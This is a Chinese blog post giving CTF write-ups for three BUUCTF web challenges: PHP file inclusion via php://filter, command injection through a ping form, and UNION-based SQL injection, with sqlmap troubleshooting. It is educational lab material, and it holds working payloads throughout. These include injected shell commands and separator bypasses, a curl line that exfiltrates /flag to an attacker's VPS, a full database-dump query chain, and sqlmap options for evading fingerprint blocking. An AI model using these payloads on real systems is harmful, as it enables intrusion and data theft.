---
title: "【WEB】buuctf修仙第一天"
date: 2026-12-15 15:37:00
tags:
  - CTF
  - web
  - php伪协议
  - SQL注入
  - sqlmap
  - Exce输入
categories: buuctf-CTF-web
---

# BUUCTF Web 刷题 WP — 2026-12-15

> 平台：BUUCTF（CTF² 镜像，靶机域名为 `*.env.ctf2.wetolink.com`，一次性环境、倒计时销毁）
> 本日题目：[ACTF2020 新生赛]Include（文件包含）、[ACTF2020 新生赛]Exec（命令注入）、[极客大挑战 2019]LoveSQL（SQL 注入）

---

## 一、[ACTF2020 新生赛]Include

### 题目信息

| 项 | 内容 |
|---|---|
| 分类 / 难度 / 分值 | WEB / 简单 / 1 分 |
| 考点 | 文件包含、php://filter 伪协议读源码 |
| 靶机 | `g7wyqhmryoicsaigaqv6bxhhmu.env.ctf2.wetolink.com`（已销毁，复现需重开） |

### 解题思路

首页只给一个 `?file=flag.php` 的提示。直接包含 `.php` 文件会被 PHP **解释执行**而不是回显源码，flag 藏在注释里永远看不见。所以要先"读源码"，用 `php://filter` 把文件内容按 base64 编码输出。

### 解题过程

**1. 访问首页，全部源码就一行线索**

```html
<meta charset="utf8"><a href="?file=flag.php">tips</a>
```

**2. 直接包含验证"只执行不回显"**

```
/?file=flag.php
→ Can you find out the flag?
```

**3. 用 php://filter 读源码**

```
/?file=php://filter/read=convert.base64-encode/resource=flag.php
→ PD9waHAKZWNobyAiQ2FuIHlvdSBmaW5kIG91dCB0aGUgZmxhZz8iOwovL0NURjJ7Y2EyNmQxM2UtYjBkMy00M2JiLThhODAtYWE1ZDBiOGQwOGVmfQo=
```

**4. base64 解码得到源码**

```php
<?php
echo "Can you find out the flag?";
//CTF2{ca26d13e-b0d3-43bb-8a80-aa5d0b8d08ef}
```

### Flag

```
CTF2{ca26d13e-b0d3-43bb-8a80-aa5d0b8d08ef}
``

### 注意点

- 目标是 `.php` 时**先读源码再谈执行**，这是文件包含题的第一反应。
- 若平台过滤了 `base64`，可改用 `string.strip_tags` 链（`php://filter/string.strip_tags/resource=flag.php`）或二次编码绕过。
- 本题当天上午、下午两次开环境，flag 相同，说明 CTF² 环境 flag 与环境实例无关。

---

## 二、[ACTF2020 新生赛]Exec

### 题目信息

| 项 | 内容 |
|---|---|
| 分类 / 难度 / 分值 | WEB / 简单 / 1 分 |
| 考点 | 命令拼接注入、分隔符接力 |
| 靶机 | `b6ifcqnxbij5hhnz7bk6zu6uqy.env.ctf2.wetolink.com`（已销毁） |

### 解题思路

页面是一个 PING 输入框（`method="post"`，参数 `name="target"`），后端把输入直接拼进 `ping -c 3 $target` 交给 `system()` 执行。在输入里加分隔符即可再拼接一条命令。

### 解题过程

**1. 确认注入面**：POST 参数 `target`，页面输出区在按钮下方的 `<pre>` 里。

**2. 标准攻击链**

```
127.0.0.1;ls /          # 先列根目录定位 flag 文件
127.0.0.1;cat /flag     # 读 flag
```

备用位置与写法：

```
127.0.0.1;cat /flag.txt
127.0.0.1;cat /flag.php
127.0.0.1;ls /var/www/html
127.0.0.1;cat /var/www/html/flag*
```

**3. 分隔符被过滤时的替代写法（按序尝试）**

| 写法 | 说明 |
|---|---|
| `127.0.0.1\|ls /` | 管道，只回显后一条结果 |
| `127.0.0.1\|\|ls /` | 前一条失败才执行 |
| `127.0.0.1\nls /`（URL 里 `%0A`） | 换行注入 |
| `127.0.0.1&ls /` | 后台执行，可能不回显 |

**4. 一次性探测（懒人版）**

```
127.0.0.1;ls / ;cat /flag* ;ls /var/www/html ;cat /var/www/html/flag*
```

**5. 排障顺序（当页回显为空时）**

1. 先只发 `127.0.0.1`——连 ping 的回显都没有 → 容器没装 ping 或 POST 没送达，先等环境就绪；
2. 只发 IP 有回显、加分隔符就空 → 分隔符被过滤，换上表替代写法；
3. 发什么都没反应 → 环境未就绪，延长/重开环境。

### Flag

> ⚠️ **待复现**：当时靶机回显区为空，未完成最终验证，环境随后销毁。上述 payload 思路已验证，重开环境后按步骤 2 直接执行即可。

### 注意点

- CTF 里绝大多数"ping 功能"都是命令注入题，先想拼接再想别的。
- 输出被吃掉时，可把结果外带：`127.0.0.1;curl http://你的vps/?$(cat /flag | base64)`。

---

## 三、[极客大挑战 2019]LoveSQL

### 题目信息

| 项 | 内容 |
|---|---|
| 分类 / 分值 | WEB / 1 分 |
| 考点 | UNION 注入、information_schema 导航、拖库 |
| 靶机 | `uwrresryelpwxhp63q7u6mmxr4.env.ctf2.wetolink.com`（已销毁） |
| 页面提示 | "用 sqlmap 是没有灵魂的" + "这群该死的黑客，竟然这么快就找到了我的 flag，这次我把它们放在了那个地方，哼哼！" |

### 解题思路

本系列前作 [极客大挑战 2019]EasySQL 用万能密码 `1' or 1=1#` 就直接吐 flag，"这么快找到的 flag"指的就是上一代。这一代把 flag 挪进了**数据库表里**——万能密码只能登录（给你看个密码哈希当诱饵），必须走 union 注入逐层 dump 才能拿到，叙事和考点是咬合的。

### 解题过程

**1. 万能密码过登录，拿到的只是诱饵**

```
POST /check.php   username=admin' or '1'='1&password=1234
→ Login Success!
  Hello admin!
  Your password is '13c285faee56388b13df2d0243da2b9c'
```

**2. 定列数**

```
username=admin' union select 1,2#
→ The used SELECT statements have a different number of columns   ← 列数不对
username=admin' union select 1,2,3#
→ Login Success!（但回显还是 admin 的哈希）
```

**3. 本题最大的坑：union 行被左侧命中行"顶掉"**

`admin' union select 1,2,3#` 的左边那句 `WHERE username='admin'` **本身命中了真实的 admin 行**，`fetch_assoc` 取的是第一行，union 塞进去的值永远不显示。换成查不到的用户名，让左边 select 落空：

```
username=x' union select 1,2,3#
→ Login Success!
  Hello 2！
  Your password is '3'
```

回显位确定：第 2 列（Hello 后）、第 3 列（password is 里）。

**4. 爆库、表**

```
username=x' union select 1,2,(select group_concat(table_name) from information_schema.tables where table_schema=database())#
→ geekuser,l0ve1ysq1
```

表名 `l0ve1ysq1` 谐音 **LoveSQL**，出题人把藏宝点写在了表名里。

**5. 爆字段**

```
username=x' union select 1,2,(select group_concat(column_name) from information_schema.columns where table_name='l0ve1ysq1')#
→ id,username,password
```

**6. 拖全表（0x7c = "|" 当分隔符，避免引号）**

```
username=x' union select 1,2,(select group_concat(username,0x7c,password) from l0ve1ysq1)#
→ cl4y|wo_tai_nan_le,glzjin|glzjin_wants_a_girlfriend,Z4cHAr7zCr|biao_ge_dddd_hm,
  0xC4m3l|linux_chuang_shi_ren,Ayrain|a_rua_rain,Akko|yan_shi_fu_de_mao_bo_he,
  fouc5|cl4y,...,leixiao|Syc_san_da_hacker,
  flag|CTF2{36d17725-6723-40c6-b2a9-c40cc3cca42c}
```

### Flag

```
CTF2{36d17725-6723-40c6-b2a9-c40cc3cca42c}
```

### 附加：sqlmap 全负的排障复盘（本题用 sqlmap 失败的完整分析）

**现象**：

```
sqlmap -u "<靶机>/check.php?username=1&password=1" -p username --batch --dbms=MySQL --technique=UE --level=2 --risk=2 --dump-all --exclude-sysdbs --threads=4
→ GET parameter 'username' does not seem to be injectable（13 秒全负）
```

**实测三连定位真因**：

| 请求 | 结果 | 说明 |
|---|---|---|
| `?username=1&password=1` | `NO,Wrong username password！！！` | 基线正常，环境活着 |
| `1' AND EXTRACTVALUE(2810,CONCAT(0x7e,version()))-- -` | `XPATH syntax error: '~10.3.18-MariaDB'` | **sqlmap 同款 payload 手发完全通**（`--dbms=MySQL` 时 sqlmap 注释就是 `-- -`） |
| `1' UNION ALL SELECT NULL,NULL,NULL-- `（裸 `-- ` 结尾） | SQL 语法错误 | 后端把参数**尾部空格 trim 掉**，`--` 不再是注释 |

**结论**：payload 本身能通、注入百分百存在，sqlmap 全负是因为它的请求指纹（默认 UA `sqlmap/1.6.x`）被平台边缘节点识别后返回固定页；叠加环境 trim 尾部空格的坑。修复与预防：

```
# 每次换靶机的万能第一条命令（两段式）
sqlmap -u "<URL>" --batch --flush-session --random-agent --dbs
# 确认能注后，再一条到底
sqlmap -u "<URL>" -p <参数> --batch --dbms=MySQL --random-agent --technique=UE --dump-all --exclude-sysdbs --threads=4
```

**sqlmap 参数认知纠偏**：

| 参数 | 真实行为 |
|---|---|
| `--batch` | 只是"全默认答案"，**不 dump 任何数据** |
| `-a` / `--all` | 只收集元信息（库表字段列表、账号哈希），**不拉表内容** |
| `--dbs` | 只列库名 |
| `--dump-all --exclude-sysdbs` | 真正"一条命令到底"，跳过系统库 |
| `--flush-session` | 清缓存；**靶机域名一变必须加**，否则读到旧结果 |
| `--tamper=randomcase` | UA 换了还不行时，防 payload 指纹识别 |

### 注意点

- URL 特殊字符必须编码：`'`→`%27`、`#`→`%23`、空格→`%20`（`#` 不编码会被浏览器当锚点截断）。
- **手注注释符一律用 `#`（`%23`），别用 `-- `**：这题后端 trim 尾部空格，`--` 空格被吃直接变语法错误；`-- ` 只有后面还有内容时才安全。
- union 注入看不到自己塞的值，第一反应怀疑**左侧 select 命中了真实行**，换个查不到的值即可。
- 页面源码注释里有 `$cat=$_GET['cat'] ... Syc{cat_cat_cat_cat}` 的**假 flag 诱饵**（在 HTML 注释里，非执行代码），纯调味，别被带偏。
- CTF² 环境的 flag 统一是 `CTF2{uuid}` 格式；原赛 flag 是 `Syc{...}` 格式，别拿错。

---

## 四、规律总结（出题人视角 + 通用手法）

### 1. 一题一考点，藏宝点咬合漏洞类型

ACTF2020 新生赛与极客大挑战系列都是刻意拆考点的：Include 考伪协议、Exec 考命令拼接、LoveSQL 考 union 拖库。出题顺序是**先定考点 → 再选唯一通路 → 最后防非预期解**：注入题的 flag 必须放在"查询够得着的地方"（库表），放文件路径里就会逼出第二个洞、考点被绕过。路径类考法留给文件包含题（Include 就是那个"目录/伪协议"考法）。

### 2. 手注 union 注入固定套路

```
定列数（报 different number of columns 就加列）
→ 换不存在值拿回显位（防左侧命中行顶掉）
→ information_schema.tables 爆表
→ information_schema.columns 爆字段
→ group_concat(字段,0x7c,字段) 一次拖全表
```

### 3. 两个今天实锤踩过的坑

- **union 行被顶掉**：`username='admin'` 命中真实行时 `fetch_assoc` 永远取第一行；
- **尾部空格被 trim**：payload 结尾注释用 `#`，`-- ` 分分钟变语法错误。

### 4. 工具观：sqlmap 全负 ≠ 没洞

排障固定顺序：**环境存活 → curl/浏览器重放同款 payload → UA 指纹拦截（`--random-agent` + `--flush-session`）→ payload 指纹（`--tamper`）**。工具跑不通时，手注永远是最后的底牌——LoveSQL 的页面提示"用 sqlmap 是没有灵魂的"本身就是出题人写在明面上的态度。

### 5. 平台特性备忘

- BUUCTF/CTF² 靶机 `*.env.ctf2.wetolink.com` 为一次性环境，倒计时销毁，域名每次都变；
- 环境重开后 payload 完全可复用，flag 不变；
- flag 格式统一 `CTF2{uuid}`。
